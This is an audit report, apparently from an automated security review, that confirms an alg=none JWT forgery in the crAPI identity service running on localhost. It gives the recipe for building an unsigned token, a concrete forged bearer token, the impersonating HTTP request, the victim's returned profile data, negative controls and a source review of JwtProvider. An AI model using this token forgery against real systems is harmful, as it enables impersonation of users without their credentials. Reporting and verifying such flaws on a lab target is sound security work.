# H9 Audit — Independent reproduction

**Hypothesis:** JwtProvider.validateJwtToken accepts unsecured PlainJWT (alg none) and returns true without signature verification, allowing forged bearer tokens via JwtAuthTokenFilter.

**Auditor method:** Independent subagent. Designed own `alg=none` PlainJWT payloads; did not read verifier evidence (`H9.md`).

**Target:** http://localhost:8888 (crAPI identity service)

## Success criterion

A self-constructed Bearer JWT with `{"alg":"none"}`, empty signature, and `sub` set to an existing user's email must return the same authenticated user data as a real RS256 login token — without knowing that user's password. Negative controls (garbage token / no auth) must not return that profile.

## Setup

Registered two users via `POST /identity/api/auth/signup`:

| Role | Email | Password |
|------|-------|----------|
| Victim | `victim_h9_1785712663@example.com` | `Password1!` (never used by attacker) |
| Attacker | `attacker_h9_1785712663@example.com` | `Password1!` |

Attacker logged in normally and received a valid RS256 Bearer token (baseline only).

## Independent forged token

Constructed without any server signing key:

```
header  = base64url({"alg":"none"})
payload = base64url({
  "sub": "victim_h9_1785712663@example.com",
  "iat": 1785712663,
  "exp": 1785716263,
  "role": "user"
})
token   = header + "." + payload + "."   # empty signature segment
```

Concrete token:

```
eyJhbGciOiJub25lIn0.eyJzdWIiOiJ2aWN0aW1faDlfMTc4NTcxMjY2M0BleGFtcGxlLmNvbSIsImlhdCI6MTc4NTcxMjY2MywiZXhwIjoxNzg1NzE2MjYzLCJyb2xlIjoidXNlciJ9.
```

Decoded header: `{"alg":"none"}`  
Decoded payload: `{"sub":"victim_h9_1785712663@example.com","iat":1785712663,"exp":1785716263,"role":"user"}`

## Live results

### 1. Impersonation with forged PlainJWT (no victim password)

```http
GET /identity/api/v2/user/dashboard HTTP/1.1
Host: localhost:8888
Authorization: Bearer eyJhbGciOiJub25lIn0.eyJzdWIiOiJ2aWN0aW1faDlfMTc4NTcxMjY2M0BleGFtcGxlLmNvbSIsImlhdCI6MTc4NTcxMjY2MywiZXhwIjoxNzg1NzE2MjYzLCJyb2xlIjoidXNlciJ9.
```

**Response: HTTP 200**

```json
{
  "id": 18,
  "name": "Victim User",
  "email": "victim_h9_1785712663@example.com",
  "number": "5551112222",
  "picture_url": null,
  "video_url": null,
  "video_name": null,
  "available_credit": 100.0,
  "video_id": 0,
  "role": "ROLE_USER"
}
```

Same forged token also authorized `GET /identity/api/v2/vehicle/vehicles` → **HTTP 200** `[]`.

### 2. Attacker’s legitimate RS256 token (control — self only)

With attacker’s real login token, dashboard returns attacker profile (`id:19`, `attacker_h9_...`), not victim. Forgery is what enables cross-user impersonation without credentials.

### 3. Negative controls

| Request | Result |
|---------|--------|
| `Authorization: Bearer x` (garbage) | HTTP 404 `{"message":"Given Email is not registered! ","status":404}` |
| No Authorization header | HTTP 404 same message |
| `alg=none` without trailing empty signature segment (`header.payload` only) | Not accepted as PlainJWT (404 / invalid) |
| `alg=None` (capital N) | Not accepted in this run |

Only a parseable unsecured JWT (`alg: none` + empty third segment) unlocks the protected identity APIs for the claimed subject.

### 4. Earlier same-class check (first user)

Also confirmed with user `audith9_1785712631@example.com`: self-forged `{"alg":"none","typ":"JWT"}` + empty sig returned full dashboard **HTTP 200** matching a real RS256 login for that user.

## Independent source review (supporting, not substitute for live test)

`targets/crapi/services/identity/src/main/java/com/crapi/config/JwtProvider.java` — `validateJwtToken`:

1. Tries `SignedJWT.parse` + signature verify (RS256/HS256 paths).
2. On `ParseException`, falls back to `PlainJWT.parse(authToken)` and **returns `true` with no verification**.

`JwtAuthTokenFilter.getUserFromToken`: for non-ApiKey Bearer tokens, if `validateJwtToken` is true, loads username from claims via `getUserNameFromJwtToken` (parse without verify) and sets Spring Security context.

That matches the live behavior exactly.

## Verdict

**audited-confirmed** — Independent live forgery of an unsecured JWT (`alg=none`, empty signature) was accepted as a Bearer token and returned another user’s authenticated dashboard data without that user’s password or any signing key.
